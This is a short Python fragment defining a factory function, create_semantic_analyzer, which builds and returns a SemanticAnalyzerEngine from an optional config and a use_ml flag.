def create_semantic_analyzer(config=None, use_ml: bool = False) -> SemanticAnalyzerEngine:
    return SemanticAnalyzerEngine(config, use_ml)
